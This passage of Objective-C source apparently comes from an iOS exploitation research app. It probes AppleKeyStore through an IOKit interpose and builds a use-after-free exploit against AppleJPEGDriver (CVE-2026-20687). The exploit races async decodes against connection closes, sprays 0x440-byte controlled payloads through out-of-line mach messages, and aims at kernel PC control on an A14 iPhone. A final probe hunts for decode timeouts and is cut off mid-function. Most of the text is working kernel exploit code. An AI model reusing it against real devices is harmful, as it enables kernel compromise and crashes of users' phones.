            size_t outsz = AKS_OUTBUF;
            uint64_t scalo[8] = {0};
            uint32_t scaln = 8;
            kern_return_t kr = IOConnectCallMethod(c, (uint32_t)sel,
                                                   NULL, 0, msg, sizeof(msg),
                                                   scalo, &scaln, outbuf, &outsz);
            int nonfill = 0;
            for (size_t i = 0; i < AKS_OUTBUF; i++) if (outbuf[i] != AKS_FILL) nonfill++;
            if (nonfill == 0 && outsz == AKS_OUTBUF) continue;
            [out appendFormat:@"  decl=%#06x sel=%3d kr=%#010x outsz=%zu nonfill=%d\n",
                decls[di], sel, kr, outsz, nonfill];
            for (size_t i = 0; i + 8 <= outsz && i + 8 <= AKS_OUTBUF; i += 8) {
                uint64_t v = 0;
                memcpy(&v, outbuf + i, 8);
                if (aks_looks_like_kptr(v))
                    [out appendFormat:@"    KPTR @+%04zx = %#018llx\n", i, v];
            }
        }
    }
    [out appendString:@"captured-handle replay done\n"];
    return out;
}

// ---- arm the interpose around a Security.framework operation ---------------
NSString *ModAKSHandleCapture(void) {
    NSMutableString *out = [NSMutableString string];
    g_aks_capture_armed = 1;
    g_aks_capture_all   = 1;      // log every call so we can see if the hook fires
    g_aks_capture_done  = 0;
    g_aks_capture_seen  = 0;
    g_aks_cap_conn      = 0;
    memset(g_aks_cap_handle, 0, 16);
    __asm__ __volatile__("dmb ish" ::: "memory");

    // First: an IOKit call of OUR OWN, to prove the interpose is live at all.
    {
        io_connect_t c = 0;
        int r = openUserClient("AppleKeyStore", 0, &c);
        if (r == 0) {
            uint8_t msg[28];
            aks_build_msg(msg, NULL, 0, 0, 0x800);
            size_t outn = AKS_OUTBUF;
            static uint8_t ob[AKS_OUTBUF];
            memset(ob, AKS_FILL, AKS_OUTBUF);
            IOConnectCallMethod(c, 1, NULL, 0, msg, sizeof msg,
                               NULL, NULL, ob, &outn);
            IOServiceClose(c);
            [out appendString:@"own IOKit call made (the hook must log it)\n"];
        } else {
            [out appendFormat:@"own IOKit open failed kr=%#x\n", r];
        }
    }

    // Drive a few Security.framework operations that reach AppleKeyStore
    // in-process.  Generic keychain items route through securityd over XPC,
    // so this tries the Secure Enclave path too and reports which one moved.
    [out appendString:@"arming the interpose and driving Security.framework\n"];
    NSData *tag = [NSData dataWithBytes:"aksprobe" length:8];
    NSDictionary *delQ = @{(id)kSecClass: (id)kSecClassKey,
                           (id)kSecAttrApplicationTag: tag};
    SecItemDelete((__bridge CFDictionaryRef)delQ);
    [out appendString:@"  SecItemDelete: done\n"];

    CFErrorRef cfErr = NULL;
    SecAccessControlRef acl = SecAccessControlCreateWithFlags(
        kCFAllocatorDefault, kSecAttrAccessibleAfterFirstUnlock, 0, &cfErr);
    if (acl) {
        NSDictionary *attrs = @{
            (id)kSecAttrKeyType:       (id)kSecAttrKeyTypeECSECPrimeRandom,
            (id)kSecAttrKeySizeInBits: @256,
            (id)kSecAttrTokenID:       (id)kSecAttrTokenIDSecureEnclave,
            (id)kSecAttrAccessControl: (__bridge id)acl,
            (id)kSecPrivateKeyAttrs: @{
                (id)kSecAttrIsPermanent:    @YES,
                (id)kSecAttrApplicationTag: tag,
            },
        };
        SecKeyRef k = SecKeyCreateRandomKey((__bridge CFDictionaryRef)attrs, &cfErr);
        if (k) {
            [out appendString:@"  SecKeyCreateRandomKey (SE): OK\n"];
            const uint8_t m[4] = {0xDE, 0xAD, 0xBE, 0xEF};
            CFDataRef mr = CFDataCreate(NULL, m, sizeof m);
            CFErrorRef e2 = NULL;
            CFDataRef sig = SecKeyCreateSignature(k,
                kSecKeyAlgorithmECDSASignatureMessageX962SHA256, mr, &e2);
            if (sig) { [out appendString:@"  SecKeyCreateSignature (SE): OK\n"];
                       CFRelease(sig); }
            else [out appendString:@"  SecKeyCreateSignature (SE): failed "
                             @"(no SE entitlement - expected for a sideloaded app)\n"];
            CFRelease(mr); CFRelease(k);
        } else {
            NSString *d = cfErr ? [(__bridge NSError *)cfErr description] : @"?";
            [out appendFormat:@"  SecKeyCreateRandomKey (SE): failed (%@)\n", d];
        }
        CFRelease(acl);
    } else {
        [out appendString:@"  SecAccessControlCreateWithFlags: failed\n"];
    }

    __asm__ __volatile__("dmb ish" ::: "memory");
    g_aks_capture_armed = 0;
    g_aks_capture_all   = 0;
    [out appendFormat:@"  hook saw %d call(s); capture_done=%d conn=%#x\n",
        g_aks_capture_seen, g_aks_capture_done, g_aks_cap_conn];
    if (g_aks_capture_seen == 0)
        [out appendString:@"  hook saw NOTHING - the interpose is not firing, so a\n"
                   @"  zero result from the OOB probe proves nothing about the bug\n"];
    SecItemDelete((__bridge CFDictionaryRef)delQ);
    return out;
}

// ---- AppleJPEGDriver decode ABI + the JpegRequest UAF ----------------------
// The public CVE-2026-20687 PoC gives the real dispatch table and struct,
// which explains our earlier dead end: we were feeding a 4096-byte filler
// buffer into sel=4, which indeed takes structIn=0x1000 - but the DECODER is
// sel=1 with an 88-byte struct.  Our 4096-byte probe of sel=4 therefore
// exercised the wrong selector entirely.
//
//   dispatch table (IOUserClient2022, 10 entries):
//     0 getTarget (no args)          5 ??? (structIn=0x1000)
//     1 decode    (structIn=0x58)    6 async decode (structIn=0xDA0)
//     2 query     (no args)          7 async encode (structIn=0xDA0)
//     3 encode    (structIn=0x58)    8 privileged (structIn=4)
//     4 ???       (structIn=0x1000)  9 privileged (no args)
//
//   AppleJPEGDriverIOStruct (0x58):
//     +0x00 sourceID   +0x08 destID     +0x14 width    +0x18 height
//     +0x20 flags(bit0=progressive)     +0x2C subsampling(0=444,1=422,3=420,4=411)
//     +0x30 asyncToken (non-zero = driver-internal async)  +0x48 codecID
//     +0x4C outWidth   +0x50 outHeight
//
//   JpegRequest (0x440, zone/pool-allocated):
//     +0x00 task_t    <- *(*(req+0)+40)() = PC control
//     +0x08 IOUserClient*
//     +0x78 queue link node (enqueued at driver self+192)
//     +0x80 self-ptr  <- first UAF read
//     +0x310 flags byte <- second UAF read
//
//   Trigger: submit N async decodes (sel=1, asyncToken != 0) on a connection,
//   then IOServiceClose.  terminatePhase1 sets isInactive BEFORE the command
//   gate, so finish_io_gated skips taggedRelease and the freed JpegRequest's
//   pointer stays in the queue at driver self+192.  A later HW completion walks
//   the stale queue and dereferences it.
//
//   On A19 Pro MTE turns that read into a tag-check fault.  On A14 (iPhone 12
//   mini) there is NO MTE, so the read succeeds - and a reclaim spray makes the
//   freed slot attacker-controlled, which is how *(*(req+0)+40)() becomes PC
//   control.  That is the reason this device and this bug are the target.

typedef struct __attribute__((packed)) {
    uint32_t sourceID;    // +0x00 source IOSurface ID (JPEG data)
    uint32_t inSize;      // +0x04 JPEG input file size
    uint32_t destID;      // +0x08 dest IOSurface ID (pixel output)
    uint32_t outSize;     // +0x0C output buffer size
    uint32_t field10;     // +0x10
    uint32_t width;       // +0x14
    uint32_t height;      // +0x18
    uint32_t field1C;     // +0x1C
    uint8_t  flags;       // +0x20 bit0=progressive
    uint8_t  pad21[3];
    uint32_t xOffset;     // +0x24
    uint32_t yOffset;     // +0x28
    uint32_t subsampling; // +0x2C 0=444 1=422 3=420 4=411
    uint64_t asyncToken;  // +0x30 non-zero = driver-internal async
    uint64_t asyncToken2; // +0x38
    uint64_t field40;     // +0x40
    uint32_t codecID;     // +0x48
    uint32_t outWidth;    // +0x4C
    uint32_t outHeight;   // +0x50
    uint32_t field54;     // +0x54
} JPEGIOStruct;

_Static_assert(sizeof(JPEGIOStruct) == 0x58, "JPEGIOStruct must be 88 bytes");

static IOSurfaceRef jpegMakeSrc(NSData *data) {
    size_t len = data.length;
    size_t allocLen = (len + 0x3FFF) & ~0x3FFFUL;
    NSDictionary *props = @{
        (id)kIOSurfaceWidth:           @(allocLen),
        (id)kIOSurfaceHeight:          @1,
        (id)kIOSurfaceBytesPerElement: @1,
        (id)kIOSurfacePixelFormat:     @0x20202020,
    };
    IOSurfaceRef s = IOSurfaceCreate((__bridge CFDictionaryRef)props);
    if (!s) return NULL;
    IOSurfaceLock(s, 0, NULL);
    memcpy(IOSurfaceGetBaseAddress(s), data.bytes, data.length);
    IOSurfaceUnlock(s, 0, NULL);
    return s;
}

static IOSurfaceRef jpegMakeDst(uint32_t w, uint32_t h) {
    NSDictionary *props = @{
        (id)kIOSurfaceWidth:           @(w),
        (id)kIOSurfaceHeight:          @(h),
        (id)kIOSurfaceBytesPerElement: @4,
        (id)kIOSurfacePixelFormat:     @0x42475241,   // 'BGRA'
    };
    return IOSurfaceCreate((__bridge CFDictionaryRef)props);
}

// Phase A: does the decode ABI even work on THIS device?  Everything else
// depends on sel=1 accepting an 88-byte struct with real surfaces.
NSString *ModJPEGABI(void) {
    NSMutableString *out = [NSMutableString string];
    io_connect_t c = 0;
    int r = openUserClient("AppleJPEGDriver", 0, &c);
    if (r != 0) { [out appendFormat:@"AppleJPEGDriver: not openable (kr=%#x)\n", r]; return out; }
    [out appendString:@"AppleJPEGDriver type=0: OPEN - ABI validation\n"];

    // every selector, with the struct size the dispatch table declares
    struct { uint32_t sel; size_t n; } d[] = {
        {0, 0}, {1, 0x58}, {2, 0}, {3, 0x58}, {4, 0x1000}, {5, 0x1000},
        {6, 0xDA0}, {7, 0xDA0}, {8, 4}, {9, 0}, {10, 0}
    };
    for (int i = 0; i < 11; i++) {
        size_t n = d[i].n;
        uint8_t *buf = n ? (uint8_t *)calloc(1, n) : NULL;
        size_t outn = n ? n : 0;
        uint8_t *ob = n ? (uint8_t *)calloc(1, n) : NULL;
        kern_return_t kr = IOConnectCallStructMethod(c, d[i].sel, buf, n, ob, &outn);
        [out appendFormat:@"  sel=%2u struct=%4zu B -> kr=%#x out=%zu B\n",
            d[i].sel, n, kr, outn];
        if (buf) free(buf);
        if (ob) free(ob);
    }

    // now a real decode: 64x64 red JPEG, source + dest surfaces
    const uint32_t W = 64, H = 64;
    UIGraphicsBeginImageContext(CGSizeMake(W, H));
    [[UIColor redColor] setFill];
    UIRectFill(CGRectMake(0, 0, W, H));
    UIImage *img = UIGraphicsGetImageFromCurrentImageContext();
    UIGraphicsEndImageContext();
    NSData *jpeg = UIImageJPEGRepresentation(img, 0.9);
    if (!jpeg) { [out appendString:@"JPEG generation failed\n"]; IOServiceClose(c); return out; }
    [out appendFormat:@"test JPEG: %lu bytes\n", (unsigned long)jpeg.length];

    IOSurfaceRef src = jpegMakeSrc(jpeg);
    IOSurfaceRef dst = jpegMakeDst(W, H);
    if (!src || !dst) {
        [out appendFormat:@"surface creation failed (src=%p dst=%p)\n", src, dst];
        if (src) CFRelease(src);
        if (dst) CFRelease(dst);
        IOServiceClose(c);
        return out;
    }
    uint32_t srcID = IOSurfaceGetID(src), dstID = IOSurfaceGetID(dst);
    [out appendFormat:@"srcID=%u dstID=%u\n", srcID, dstID];

    JPEGIOStruct in, o;
    // sync decode
    memset(&in, 0, sizeof in);
    in.sourceID = srcID; in.inSize = (uint32_t)jpeg.length;
    in.destID = dstID;   in.outSize = W * H * 4;
    in.width = W; in.height = H; in.subsampling = 0;
    size_t os = sizeof o;
    kern_return_t kr = IOConnectCallStructMethod(c, 1, &in, sizeof in, &o, &os);
    [out appendFormat:@"sel=1 sync decode (444) -> kr=%#x out=%zu B\n", kr, os];

    // async decode - the token is what makes the driver keep the request queued
    memset(&in, 0, sizeof in);
    in.sourceID = srcID; in.inSize = (uint32_t)jpeg.length;
    in.destID = dstID;   in.outSize = W * H * 4;
    in.width = W; in.height = H; in.outWidth = W; in.outHeight = H;
    in.subsampling = 3; in.asyncToken = 0x4141;
    os = sizeof o;
    kr = IOConnectCallStructMethod(c, 1, &in, sizeof in, &o, &os);
    [out appendFormat:@"sel=1 async decode (420, token=0x4141) -> kr=%#x\n", kr];

    // sel=6 is the explicitly-async decode with a 0xDA0 struct
    uint8_t *big = (uint8_t *)calloc(1, 0xDA0);
    if (big) {
        JPEGIOStruct *b = (JPEGIOStruct *)big;
        b->sourceID = srcID; b->inSize = (uint32_t)jpeg.length;
        b->destID = dstID;   b->outSize = W * H * 4;
        b->width = W; b->height = H; b->outWidth = W; b->outHeight = H;
        b->subsampling = 3; b->asyncToken = 0x4142;
        size_t bo = 0xDA0;
        kr = IOConnectCallStructMethod(c, 6, big, 0xDA0, big, &bo);
        [out appendFormat:@"sel=6 async decode (0xDA0) -> kr=%#x out=%zu B\n", kr, bo];
        free(big);
    }
    CFRelease(src); CFRelease(dst);
    IOServiceClose(c);
    [out appendString:@"ABI validation done\n"];
    return out;
}

// ---- the JpegRequest UAF ---------------------------------------------------
// Device-verified on iPhone13,1 (12 mini, A14) iOS 26.2 23C5027f:
//   sel=1 with the 88-byte struct is accepted, and an ASYNC decode
//   (asyncToken != 0) returns kr=0.  That is the trigger.
//
// Mechanism (CVE-2026-20687):
//   queue_io_gated pushes (req + 0x78) into the per-codec vector at driver
//   self+192.  A sync decode that TIMES OUT frees the request with pool_free()
//   without dequeuing that node.  A later HW completion walks the stale queue:
//       node_ptr = vector[i];        // freed req + 0x78
//       req2 = *(node_ptr + 0x8);    // UAF read of req+0x80
//   and on the A14 there is NO MTE, so this read SUCCEEDS instead of faulting.
//
// Object model (JpegRequest, 0x440 bytes, zone/pool-allocated):
//   +0x00  task_t      <- *(*(req+0)+40)()  = PC control
//   +0x08  IOUserClient*
//   +0x78  queue link node
//   +0x80  self-ptr    <- first UAF read
//   +0x310 flags byte  <- second UAF read
//
// So the goal is: free a JpegRequest whose node is still queued, reclaim the
// 0x440 slot with controlled data, and let the stale walk dereference OUR
// bytes.  The public PoC's reclaim strategy is victim->close->reclaim cycles
// plus an OOL mach_msg spray of exactly 0x440 bytes.
//
// SAFETY: this is expected to panic.  Everything is logged to a file in the app
// container as it happens, because on a kernel panic the streamed stdout dies
// with it - the file survives the reboot and is read back afterwards.

static NSString *jpegUAFFile(void) {
    NSString *d = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                      NSUserDomainMask, YES) firstObject];
    return [d stringByAppendingPathComponent:@"jpeguaf.log"];
}

static void jpegUAFFlog(NSString *line) {
    @autoreleasepool {
        NSString *p = jpegUAFFile();
        NSString *s = [line stringByAppendingString:@"\n"];
        NSFileHandle *fh = [NSFileHandle fileHandleForWritingAtPath:p];
        if (!fh) {
            [s writeToFile:p atomically:YES encoding:NSUTF8StringEncoding error:nil];
            return;
        }
        @try { [fh seekToEndOfFile]; [fh writeData:[s dataUsingEncoding:NSUTF8StringEncoding]]; }
        @catch (NSException *e) { }
        @finally { [fh synchronizeFile]; [fh closeFile]; }
    }
}

// One async decode; returns kr.
static kern_return_t jpegAsyncDecode(io_connect_t c, uint32_t srcID, uint32_t dstID,
                                     uint32_t W, uint32_t H, uint64_t token) {
    JPEGIOStruct in, o;
    memset(&in, 0, sizeof in);
    in.sourceID = srcID;
    in.inSize   = W * H;
    in.destID   = dstID;
    in.outSize  = W * H * 4;
    in.width    = W; in.height = H;
    in.outWidth = W; in.outHeight = H;
    in.subsampling = 3;
    in.asyncToken  = token;
    size_t os = sizeof o;
    return IOConnectCallStructMethod(c, 1, &in, sizeof in, &o, &os);
}

// Driver health: open a fresh connection, call sel=2 (query), close.
// NOTE: svc==0 used to mean "look the service up yourself" but the callers
// passed 0 literally, so IOServiceOpen(0, ...) failed immediately and every
// health check reported BROKEN even on a perfectly healthy driver.  That is
// exactly what happened in round 6: "driver BROKEN" was this bug, not the
// driver - the ABI module opened the same driver fine right afterwards.
static BOOL jpegHealth(io_service_t svc) {
    if (!svc) {
        svc = IOServiceGetMatchingService(kIOMainPortDefault,
                IOServiceNameMatching("AppleJPEGDriver"));
        if (!svc) svc = IOServiceGetMatchingService(kIOMainPortDefault,
                    IOServiceMatching("AppleJPEGDriver"));
        if (!svc) return NO;
    }
    io_connect_t c = 0;
    if (IOServiceOpen(svc, mach_task_self(), 0, &c) != KERN_SUCCESS || !c) return NO;
    kern_return_t kr = IOConnectCallMethod(c, 2, NULL, 0, NULL, 0,
                                          NULL, NULL, NULL, NULL);
    IOServiceClose(c);
    return kr == KERN_SUCCESS;
}

NSString *ModJPEGUAF(void) {
    NSMutableString *out = [NSMutableString string];
    // fresh log for this run
    [@"" writeToFile:jpegUAFFile() atomically:YES
             encoding:NSUTF8StringEncoding error:nil];

    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault,
                        IOServiceNameMatching("AppleJPEGDriver"));
    if (!svc) svc = IOServiceGetMatchingService(kIOMainPortDefault,
                        IOServiceMatching("AppleJPEGDriver"));
    if (!svc) { [out appendString:@"AppleJPEGDriver: service not found\n"]; return out; }

    if (!jpegHealth(svc)) {
        [out appendString:@"driver BROKEN before we started - reboot needed\n"];
        jpegUAFFlog(@"driver broken at start");
        IOObjectRelease(svc);
        return out;
    }
    jpegUAFFlog(@"driver healthy at start");
    [out appendString:@"driver healthy\n"];

    // 2048x2048 as in the public PoC
    const uint32_t W = 2048, H = 2048;
    UIGraphicsBeginImageContext(CGSizeMake(W, H));
    [[UIColor redColor] setFill];
    UIRectFill(CGRectMake(0, 0, W, H));
    UIImage *im = UIGraphicsGetImageFromCurrentImageContext();
    UIGraphicsEndImageContext();
    NSData *jpeg = UIImageJPEGRepresentation(im, 0.9);
    if (!jpeg) { [out appendString:@"JPEG generation failed\n"]; IOObjectRelease(svc); return out; }
    IOSurfaceRef src = jpegMakeSrc(jpeg);
    IOSurfaceRef dst = jpegMakeDst(W, H);
    if (!src || !dst) {
        [out appendFormat:@"surface creation failed (src=%p dst=%p)\n", src, dst];
        if (src) CFRelease(src);
        if (dst) CFRelease(dst);
        IOObjectRelease(svc);
        return out;
    }
    uint32_t srcID = IOSurfaceGetID(src), dstID = IOSurfaceGetID(dst);
    jpegUAFFlog([NSString stringWithFormat:@"src=%u dst=%u jpeg=%lu B",
                 srcID, dstID, (unsigned long)jpeg.length]);
    [out appendFormat:@"src=%u dst=%u jpeg=%lu B\n", srcID, dstID,
        (unsigned long)jpeg.length];

    int64_t wiredBefore = 0;
    {
        vm_statistics64_data_t v; mach_msg_type_number_t n = HOST_VM_INFO64_COUNT;
        if (host_statistics64(mach_host_self(), HOST_VM_INFO64,
                              (host_info64_t)&v, &n) == KERN_SUCCESS)
            wiredBefore = (int64_t)v.wire_count;
    }

    // ---------------- Phase 1: sequential victim -> reclaim ----------------
    const int CYCLES = 100, V_REQS = 5, R_CONNS = 3, R_REQS = 3;
    int victimTotal = 0, reclaimTotal = 0, healthOK = 0, healthTotal = 0;
    BOOL healthy = YES;
    jpegUAFFlog(@"phase 1: sequential victim->reclaim");
    for (int cyc = 0; cyc < CYCLES; cyc++) {
        io_connect_t v = 0;
        if (IOServiceOpen(svc, mach_task_self(), 0, &v) == KERN_SUCCESS && v) {
            for (int j = 0; j < V_REQS; j++) {
                if (jpegAsyncDecode(v, srcID, dstID, W, H, 0x4141 + j) == KERN_SUCCESS)
                    victimTotal++;
            }
            IOServiceClose(v);          // <- frees the requests, leaves nodes queued
        }
        for (int r = 0; r < R_CONNS; r++) {
            io_connect_t rc = 0;
            if (IOServiceOpen(svc, mach_task_self(), 0, &rc) == KERN_SUCCESS && rc) {
                for (int j = 0; j < R_REQS; j++) {
                    if (jpegAsyncDecode(rc, srcID, dstID, W, H, 0xBEEF + j) == KERN_SUCCESS)
                        reclaimTotal++;
                }
                IOServiceClose(rc);
            }
        }
        if ((cyc + 1) % 25 == 0) {
            usleep(200000);
            healthy = jpegHealth(svc);
            healthTotal++;
            if (healthy) healthOK++;
            NSString *l = [NSString stringWithFormat:@"  [%d] %@ wired=%+lld v=%d r=%d",
                cyc + 1, healthy ? @"OK" : @"BAD",
                (long long)0, victimTotal, reclaimTotal];
            jpegUAFFlog(l);
            [out appendFormat:@"%@\n", l];
            if (!healthy) break;
        }
    }
    jpegUAFFlog([NSString stringWithFormat:@"phase 1 done healthy=%d", healthy]);

    // ---------------- Phase 2: concurrent race + OOL spray -----------------
    if (healthy) {
        const int ITERS = 50;
        __block int32_t raceV = 0, raceR = 0, raceS = 0;
        jpegUAFFlog(@"phase 2: concurrent race + OOL spray");

        mach_port_t sprayPort = MACH_PORT_NULL;
        mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &sprayPort);
        mach_port_insert_right(mach_task_self(), sprayPort, sprayPort,
                               MACH_MSG_TYPE_MAKE_SEND);

        dispatch_group_t g = dispatch_group_create();

        // victim thread: open -> submit -> close (creates the stale pointers)
        dispatch_group_async(g, dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            for (int i = 0; i < ITERS; i++) {
                io_connect_t c = 0;
                if (IOServiceOpen(svc, mach_task_self(), 0, &c) != KERN_SUCCESS || !c) continue;
                for (int j = 0; j < 5; j++)
                    if (jpegAsyncDecode(c, srcID, dstID, W, H, 0xDEAD + j) == KERN_SUCCESS)
                        __sync_fetch_and_add(&raceV, 1);
                IOServiceClose(c);
            }
        });
        // reclaimer thread: same-pool allocations to fill the freed slots
        dispatch_group_async(g, dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            for (int i = 0; i < ITERS; i++) {
                io_connect_t c = 0;
                if (IOServiceOpen(svc, mach_task_self(), 0, &c) != KERN_SUCCESS || !c) continue;
                for (int j = 0; j < 5; j++)
                    if (jpegAsyncDecode(c, srcID, dstID, W, H, 0xCAFE + j) == KERN_SUCCESS)
                        __sync_fetch_and_add(&raceR, 1);
                IOServiceClose(c);
            }
        });
        // OOL spray thread: kalloc(0x440) with a controlled payload
        dispatch_group_async(g, dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            uint8_t *payload = calloc(0x440, 1);
            if (!payload) return;
            memset(payload, 'J', 0x440);
            memset(payload + 0x80, 0, 8);   // self-ptr = NULL -> the stale walk
                                             // reads 0 instead of garbage
            payload[0x310] = 0;             // flags = 0
            for (int i = 0; i < ITERS * 10; i++) {
                struct {
                    mach_msg_header_t         h;
                    mach_msg_body_t           b;
                    mach_msg_ool_descriptor_t ool;
                } m;
                memset(&m, 0, sizeof m);
                m.h.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_MAKE_SEND, 0)
                                | MACH_MSGH_BITS_COMPLEX;
                m.h.msgh_size = sizeof m;
                m.h.msgh_remote_port = sprayPort;
                m.b.msgh_descriptor_count = 1;
                m.ool.address = payload;
                m.ool.size = 0x440;
                m.ool.deallocate = FALSE;
                m.ool.type = MACH_MSG_OOL_DESCRIPTOR;
                if (mach_msg(&m.h, MACH_SEND_MSG | MACH_SEND_TIMEOUT,
                             sizeof m, 0, MACH_PORT_NULL, 0, MACH_PORT_NULL)
                    == KERN_SUCCESS)
                    __sync_fetch_and_add(&raceS, 1);
            }
            free(payload);
        });

        dispatch_group_wait(g, dispatch_time(DISPATCH_TIME_NOW, 60 * NSEC_PER_SEC));
        mach_port_destroy(mach_task_self(), sprayPort);
        NSString *l = [NSString stringWithFormat:@"phase 2 done v=%d r=%d s=%d",
                       (int)raceV, (int)raceR, (int)raceS];
        jpegUAFFlog(l);
        [out appendFormat:@"%@\n", l];
    }

    // ---------------- results ----------------
    usleep(500000);
    int64_t wiredAfter = 0;
    {
        vm_statistics64_data_t v; mach_msg_type_number_t n = HOST_VM_INFO64_COUNT;
        if (host_statistics64(mach_host_self(), HOST_VM_INFO64,
                              (host_info64_t)&v, &n) == KERN_SUCCESS)
            wiredAfter = (int64_t)v.wire_count;
    }
    BOOL stillHealthy = jpegHealth(svc);
    NSString *res = [NSString stringWithFormat:
        @"results: phase1 v=%d r=%d health %d/%d | wired delta=%+lld | driver %@",
        victimTotal, reclaimTotal, healthOK, healthTotal,
        (long long)(wiredAfter - wiredBefore),
        stillHealthy ? @"OK" : @"BROKEN"];
    jpegUAFFlog(res);
    [out appendFormat:@"%@\n", res];
    [out appendFormat:@"full log: %@\n", jpegUAFFile()];

    IOObjectRelease(svc);
    CFRelease(src); CFRelease(dst);
    return out;
}

// ---- find the SYNC decode that times out -----------------------------------
// The UAF run completed without a panic: 500 victim async requests, 900
// reclaim requests, driver healthy 4/4, wired delta 0.  So the stale queue was
// never walked.  The reason is that the public PoC's panic is DEFERRED to
// Camera, which performs a SYNC decode that waits 10s and then times out - and
// it is the timeout path that calls pool_free() without dequeuing (req+0x78).
// Our sync decode returns 0xe00002c2 (bad argument) while the same struct with
// asyncToken != 0 returns kr=0, so the sync path validates something the async
// path does not.  This isolates that variable: same struct, asyncToken 0 vs
// non-zero, then one field at a time.
// ---- hunt the decode that never completes ----------------------------------
// The sync probe showed sel=1 with asyncToken=0 answers kr=0 in 0 ms for
// almost every field combination, so a working sync decode is in hand.  But
// the UAF needs a decode that TIMES OUT: the timeout path is what calls
// pool_free() without dequeuing (req+0x78), and that is the only place the
// JpegRequest is freed while its queue node is still live.
//
// (The async path does not free it at all - it leaks a retain, which is a
// different bug and produces no UAF.)
//
// So: make the hardware decode unable to finish.  Candidates are a source
// surface that is not really a JPEG, a JPEG truncated at various offsets, a
// declared input size far larger than the data actually present, a destination
// surface too small for the output, and enough concurrent sync decodes to
// saturate the codec pool.  Each call is timed, because a stall shows up as a
// call that takes ~10 s instead of 0 ms.
NSString *ModJPEGStallHunt(void) {
    NSMutableString *out = [NSMutableString string];
    io_connect_t c = 0;
    int r = openUserClient("AppleJPEGDriver", 0, &c);
    if (r != 0) { [out appendFormat:@"AppleJPEGDriver: not openable (kr=%#x)\n", r]; return out; }

    void (^call)(const char *, JPEGIOStruct) = ^(const char *label, JPEGIOStruct in) {
        JPEGIOStruct o; size_t os = sizeof o;
        uint64_t t0 = clock_gettime_nsec_np(CLOCK_MONOTONIC);
        kern_return_t kr = IOConnectCallStructMethod(c, 1, &in, sizeof in, &o, &os);
        uint64_t dt = clock_gettime_nsec_np(CLOCK_MONOTONIC) - t0;
        [out appendFormat:@"%-44s kr=%#x %6llu ms\n", label, kr,
            (unsigned long long)(dt / 1000000ULL)];
    };

    NSData *jbig = nil;
    const uint32_t sizes[] = {64, 512, 1024, 2048};
    for (int i = 0; i < 4; i++) {
        uint32_t W = sizes[i], H = sizes[i];
        UIGraphicsBeginImageContext(CGSizeMake(W, H));
        [[UIColor redColor] setFill];
        UIRectFill(CGRectMake(0, 0, W, H));
        UIImage *im = UIGraphicsGetImageFromCurrentImageContext();
        UIGraphicsEndImageContext();
        NSData *j = UIImageJPEGRepresentation(im, 0.9);
        if (!j) continue;
        IOSurfaceRef s = jpegMakeSrc(j), d = jpegMakeDst(W, H);
        if (!s || !d) { if (s) CFRelease(s); if (d) CFRelease(d); continue; }
        JPEGIOStruct in; memset(&in, 0, sizeof in);
        in.sourceID = IOSurfaceGetID(s); in.destID = IOSurfaceGetID(d);
        in.width = W; in.height = H; in.outWidth = W; in.outHeight = H;
        in.subsampling = 3; in.inSize = (uint32_t)j.length;
        in.outSize = W * H * 4;
        call([[NSString stringWithFormat:@"real JPEG %ux%u (%lu B)", W, H,
               (unsigned long)j.length] UTF8String], in);
        if (i == 3) jbig = j;
        CFRelease(s); CFRelease(d);
    }
    if (!jbig) { IOServiceClose(c); [out appendString:@"no large JPEG - done\n"]; return out; }

    // 2. garbage source
    {
        size_t n = (jbig.length + 0x3FFF) & ~0x3FFFUL;
        NSDictionary *props = @{
            (id)kIOSurfaceWidth: @(n), (id)kIOSurfaceHeight: @1,
            (id)kIOSurfaceBytesPerElement: @1, (id)kIOSurfacePixelFormat: @0x20202020};
        IOSurfaceRef s = IOSurfaceCreate((__bridge CFDictionaryRef)props);
        IOSurfaceRef d = jpegMakeDst(2048, 2048);
        if (s && d) {
            IOSurfaceLock(s, 0, NULL);
            memset(IOSurfaceGetBaseAddress(s), 0x41, jbig.length);
            IOSurfaceUnlock(s, 0, NULL);
            JPEGIOStruct in; memset(&in, 0, sizeof in);
            in.sourceID = IOSurfaceGetID(s); in.destID = IOSurfaceGetID(d);
            in.width = 2048; in.height = 2048; in.outWidth = 2048; in.outHeight = 2048;
            in.subsampling = 3; in.inSize = (uint32_t)jbig.length;
            in.outSize = 2048 * 2048 * 4;
            call("garbage source (0x41 fill)", in);
        }
        if (s) CFRelease(s);
        if (d) CFRelease(d);
    }

    // 3. truncated JPEGs, declaring the full size
    {
        const double fracs[] = {0.5, 0.25, 0.1, 0.02};
        for (int i = 0; i < 4; i++) {
            size_t cut = (size_t)(jbig.length * fracs[i]);
            if (cut < 16) continue;
            size_t n = (jbig.length + 0x3FFF) & ~0x3FFFUL;
            NSDictionary *props = @{
                (id)kIOSurfaceWidth: @(n), (id)kIOSurfaceHeight: @1,
                (id)kIOSurfaceBytesPerElement: @1, (id)kIOSurfacePixelFormat: @0x20202020};
            IOSurfaceRef s = IOSurfaceCreate((__bridge CFDictionaryRef)props);
            IOSurfaceRef d = jpegMakeDst(2048, 2048);
            if (s && d) {
                IOSurfaceLock(s, 0, NULL);
                memcpy(IOSurfaceGetBaseAddress(s), jbig.bytes, cut);
                IOSurfaceUnlock(s, 0, NULL);
                JPEGIOStruct in; memset(&in, 0, sizeof in);
                in.sourceID = IOSurfaceGetID(s); in.destID = IOSurfaceGetID(d);
                in.width = 2048; in.height = 2048; in.outWidth = 2048; in.outHeight = 2048;
                in.subsampling = 3;
                in.inSize = (uint32_t)jbig.length;   // declare MORE than present
                in.outSize = 2048 * 2048 * 4;
                call([[NSString stringWithFormat:@"truncated %.0f%% (declared %lu)",
                       fracs[i] * 100, (unsigned long)jbig.length] UTF8String], in);
            }
            if (s) CFRelease(s);
            if (d) CFRelease(d);
        }
    }

    // 4. dest surface too small for the output
    {
        IOSurfaceRef s = jpegMakeSrc(jbig);
        IOSurfaceRef d = jpegMakeDst(16, 16);
        if (s && d) {
            JPEGIOStruct in; memset(&in, 0, sizeof in);
            in.sourceID = IOSurfaceGetID(s); in.destID = IOSurfaceGetID(d);
            in.width = 2048; in.height = 2048; in.outWidth = 2048; in.outHeight = 2048;
